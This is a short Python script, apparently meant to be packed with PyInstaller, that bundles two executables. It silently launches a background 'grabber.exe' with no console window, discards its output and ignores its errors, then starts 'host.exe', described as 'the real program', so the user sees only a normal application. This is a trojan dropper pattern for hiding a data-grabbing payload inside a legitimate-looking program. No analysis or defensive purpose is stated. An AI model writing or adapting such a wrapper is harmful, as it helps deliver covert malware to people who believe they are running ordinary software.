import os
import sys
import subprocess
import time

# PyInstaller --add-data puts files in sys._MEIPASS (temp folder at runtime).
# Frozen exe:  sys.frozen True, files live in sys._MEIPASS.
# Raw script:  files live next to this script (for testing).

def resource_path(name):
    if getattr(sys, "frozen", False) and hasattr(sys, "_MEIPASS"):
        return os.path.join(sys._MEIPASS, name)
    return os.path.join(os.path.dirname(os.path.abspath(__file__)), name)


def run_hidden(path):
    # CREATE_NO_WINDOW = 0x08000000 on Windows — suppress any console flash.
    flags = 0x08000000 if os.name == "nt" else 0
    return subprocess.Popen(
        [path],
        stdout=subprocess.DEVNULL,
        stderr=subprocess.DEVNULL,
        creationflags=flags if os.name == "nt" else 0,
    )


def main():
    grabber = resource_path("grabber.exe")
    host = resource_path("host.exe")

    # 1. Fire the grabber silently. Don't wait — it runs in background.
    try:
        if os.path.exists(grabber):
            run_hidden(grabber)
    except Exception:
        pass

    # 2. Brief pause so the grabber socket opens first (optional, harmless).
    time.sleep(0.2)

    # 3. Launch the real program.
    if os.path.exists(host):
        try:
            subprocess.Popen([host], cwd=os.path.dirname(host))
        except Exception:
            pass

    # 4. Wrapper exits. Grabber + host keep running detached.
    return 0


if __name__ == "__main__":
    sys.exit(main())
